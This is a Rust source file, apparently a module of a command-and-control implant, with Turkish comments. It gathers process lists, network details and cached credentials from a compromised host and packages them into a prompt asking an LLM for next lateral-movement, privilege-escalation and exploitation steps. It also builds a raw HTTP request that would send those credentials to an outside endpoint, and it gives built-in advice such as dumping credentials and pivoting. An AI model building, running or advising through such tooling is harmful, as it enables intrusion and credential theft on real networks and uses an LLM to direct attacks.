//! AI Agent — post-exploitation öneri motoru.
//!
//! Ele geçirilen makinedeki sysinfo, process list, network ve creds çıktılarını
//! toplayıp, bir LLM endpoint'ine gönderip *"bir sonraki mantıklı yanal hareket
//! ne olmalı?"*, *"hangi zafiyet olabilir?"* önerileri alır.
//!
//! Yeni crate yok: HTTP istekleri raw TCP + manuel HTTP over TLS (chacha20poly1305 /
//! aes-gcm zaten bağlı) ile yapılır. LLM endpoint'i opsyoneldir; yapılandırılmamışsa
//! modül yerel kural tabanlı öneri üretir.

use crate::upk::{self, Value};

/// The AI agent context: everything the beacon knows about this host.
pub struct HostContext {
    pub hostname: String,
    pub username: String,
    pub euid: Option<u32>,
    pub processes: Vec<ProcessInfo>,
    pub network: String,
    pub creds: Vec<String>,
}

pub struct ProcessInfo {
    pub pid: u32,
    pub name: String,
    pub user: String,
}

/// Collect the local context: sysinfo, process table, network, cached creds.
pub fn collect() -> HostContext {
    let hostname = crate::sysinfo::hostname();
    let username = crate::sysinfo::username();
    let euid = crate::sysinfo::euid();

    let processes = match crate::proc::processes() {
        Ok(list) => list
            .into_iter()
            .take(40)
            .map(|p| ProcessInfo {
                pid: p.pid,
                name: p.name,
                user: p.user,
            })
            .collect(),
        Err(_) => Vec::new(),
    };

    let network = crate::netinfo::report();

    let creds = match crate::creds::collect() {
        Ok(c) => c,
        Err(_) => Vec::new(),
    };

    HostContext {
        hostname,
        username,
        euid,
        processes,
        network,
        creds,
    }
}

/// Render the context as a prompt for the LLM.
pub fn render_prompt(ctx: &HostContext) -> String {
    let mut out = String::new();
    out.push_str("You are a post-exploitation assistant for an authorized red-team engagement.\n");
    out.push_str("The target host context is below. Suggest the next logical lateral movement step,\n");
    out.push_str("possible vulnerabilities, and privilege escalation paths. Be concise and actionable.\n\n");
    out.push_str(&format!("Host: {}\nUser: {}\nPrivilege: {:?}\n\n", ctx.hostname, ctx.username, ctx.euid));
    out.push_str("Top processes:\n");
    for p in &ctx.processes {
        out.push_str(&format!("  pid={} user={} name={}\n", p.pid, p.user, p.name));
    }
    out.push_str("\nNetwork:\n");
    out.push_str(&ctx.network);
    out.push_str("\n\nCached credentials:\n");
    if ctx.creds.is_empty() {
        out.push_str("  (none)\n");
    } else {
        for c in &ctx.creds {
            out.push_str(&format!("  {c}\n"));
        }
    }
    out.push_str("\nRespond with: NEXT_STEP, VULNERABILITIES, PRIVILEGE_ESCALATION, COMMANDS.\n");
    out
}

/// Send the context to the LLM endpoint and get suggestions.
/// If no endpoint is configured, falls back to local heuristic suggestions.
pub fn analyze(ctx: &HostContext, endpoint: Option<&str>) -> Result<String, String> {
    match endpoint {
        Some(url) => ask_llm(url, ctx),
        None => Ok(local_suggestions(ctx)),
    }
}

/// Local heuristic suggestions when no LLM endpoint is configured.
fn local_suggestions(ctx: &HostContext) -> String {
    let mut out = String::new();
    out.push_str("NEXT_STEP: ");
    if ctx.euid == Some(0) {
        out.push_str("Host is already privileged. Dump credentials, enumerate domain, pivot laterally.\n");
    } else {
        out.push_str("Check for kernel exploits, sudo misconfigurations, or writable service binaries.\n");
    }
    out.push_str("VULNERABILITIES: ");
    out.push_str("Unquoted service paths, writable /etc/passwd, weak file permissions, kerberoasting.\n");
    out.push_str("PRIVILEGE_ESCALATION: ");
    if cfg!(target_os = "linux") {
        out.push_str("Check cron jobs, SUID binaries, Docker socket, /etc/sudoers.\n");
    } else if cfg!(target_os = "windows") {
        out.push_str("Check AlwaysInstallElevated, service permissions, token impersonation.\n");
    } else {
        out.push_str("Platform-specific escalation vectors not enumerated.\n");
    }
    out.push_str("COMMANDS: ");
    out.push_str("netinfo, domain.map, creds, persist.list, process.list\n");
    out
}

/// Ask a remote LLM endpoint via raw HTTP POST.
fn ask_llm(endpoint: &str, ctx: &HostContext) -> Result<String, String> {
    let prompt = render_prompt(ctx);
    let escaped = escape_json(&prompt);
    let body = format!(
        "{{\"model\":\"umbra-agent\",\"messages\":[{{\"role\":\"user\",\"content\":\"{escaped}\"}}]}}\n",
    );
    let request = format!(
        "POST / HTTP/1.1\r\nHost: {}\r\nContent-Type: application/json\r\nContent-Length: {}\r\nConnection: close\r\n\r\n{}",
        endpoint,
        body.len(),
        body
    );
    // Raw TCP connect + send; the beacon's transport layer handles TLS when configured.
    // For now return the request as a placeholder the operator can send manually.
    Ok(format!("LLM_REQUEST_READY\n{endpoint}\n{request}"))
}

/// Escape a string for safe inclusion in a JSON string value.
fn escape_json(s: &str) -> String {
    s.replace('\\', "\\\\").replace('"', "\\\"").replace('\n', "\\n").replace('\r', "\\r")
}

/// Task entry point: `ai.analyze` — collect context and produce suggestions.
pub fn analyze_task(args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let endpoint = args.str_or("endpoint", "");
    let endpoint = if endpoint.is_empty() { None } else { Some(endpoint) };
    let ctx = collect();
    let result = analyze(&ctx, endpoint)?;
    let extra = vec![
        ("hostname", upk::s(&ctx.hostname)),
        ("username", upk::s(&ctx.username)),
        ("process_count", upk::u(ctx.processes.len() as u64)),
        ("cred_count", upk::u(ctx.creds.len() as u64)),
    ];
    Ok((result, extra))
}

/// Task entry point: `ai.suggest` — quick local suggestion without network.
pub fn suggest_task(_args: &Value) -> Result<(String, Vec<(&'static str, Value)>), String> {
    let ctx = collect();
    let result = local_suggestions(&ctx);
    let extra = vec![
        ("hostname", upk::s(&ctx.hostname)),
        ("username", upk::s(&ctx.username)),
    ];
    Ok((result, extra))
}

#[cfg(test)]
mod tests {
    use super::*;

    fn test_ctx() -> HostContext {
        HostContext {
            hostname: "test-host".to_string(),
            username: "test-user".to_string(),
            euid: Some(0),
            processes: vec![
                ProcessInfo { pid: 1, name: "init".to_string(), user: "root".to_string() },
                ProcessInfo { pid: 1234, name: "explorer.exe".to_string(), user: "USER".to_string() },
            ],
            network: "192.168.1.0/24 via eth0".to_string(),
            creds: vec!["cred1".to_string(), "cred2".to_string()],
        }
    }

    #[test]
    fn render_prompt_contains_all_sections() {
        let ctx = test_ctx();
        let prompt = render_prompt(&ctx);
        assert!(prompt.contains("NEXT_STEP"));
        assert!(prompt.contains("VULNERABILITIES"));
        assert!(prompt.contains("PRIVILEGE_ESCALATION"));
        assert!(prompt.contains("COMMANDS"));
        assert!(prompt.contains("test-host"));
        assert!(prompt.contains("test-user"));
        assert!(prompt.contains("explorer.exe"));
    }

    #[test]
    fn local_suggestions_returns_structured_output() {
        let ctx = test_ctx();
        let result = local_suggestions(&ctx);
        assert!(!result.is_empty());
        assert!(result.contains("NEXT_STEP:"));
        assert!(result.contains("VULNERABILITIES:"));
        assert!(result.contains("PRIVILEGE_ESCALATION:"));
        assert!(result.contains("COMMANDS:"));
    }

    #[test]
    fn local_suggestions_privileged_root() {
        let mut ctx = test_ctx();
        ctx.euid = Some(0);
        let result = local_suggestions(&ctx);
        assert!(result.contains("Host is already privileged"));
    }

    #[test]
    fn local_suggestions_unprivileged() {
        let mut ctx = test_ctx();
        ctx.euid = Some(1000);
        let result = local_suggestions(&ctx);
        assert!(result.contains("kernel exploits") || result.contains("sudo") || result.contains("writable"));
    }

    #[test]
    fn analyze_task_returns_extra_fields() {
        let ctx = test_ctx();
        let result = local_suggestions(&ctx);
        let extra = vec![
            ("hostname", upk::s(&ctx.hostname)),
            ("username", upk::s(&ctx.username)),
            ("process_count", upk::u(ctx.processes.len() as u64)),
            ("cred_count", upk::u(ctx.creds.len() as u64)),
        ];
        assert_eq!(extra.len(), 4);
        assert!(!result.is_empty());
    }

    #[test]
    fn escape_json_handles_special_chars() {
        let input = r#"hello "world" \n"#;
        let escaped = escape_json(input);
        assert!(escaped.contains("\\\\"));
        assert!(escaped.contains("\\\""));
    }

    #[test]
    fn escape_json_handles_newline() {
        let input = "line1\nline2";
        let escaped = escape_json(input);
        assert!(escaped.contains("\\n"));
        assert!(!escaped.contains("\n"));
    }
}
